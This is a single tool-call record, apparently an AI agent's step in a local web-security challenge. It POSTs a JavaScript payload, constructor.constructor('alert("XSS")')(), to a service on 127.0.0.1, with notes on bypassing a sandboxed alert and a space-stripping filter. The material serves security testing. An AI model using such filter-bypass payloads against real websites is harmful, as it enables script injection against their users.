# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, constructor.constructor creates function in different scope potentially bypassing sandboxed alert, no spaces so space-strip filter won't corrupt syntax","directly_call_identifier":"try_constructor_nospace_alert","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=constructor.constructor('alert(\"XSS\")')()","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32794/page"},"identifier":"constructor_nospace_alert","next_movements":[{"id":"space_strip_bypass","op":"doing"},{"id":"bypass_alert_unconfigurable","op":"doing"}],"server_name":""}
```

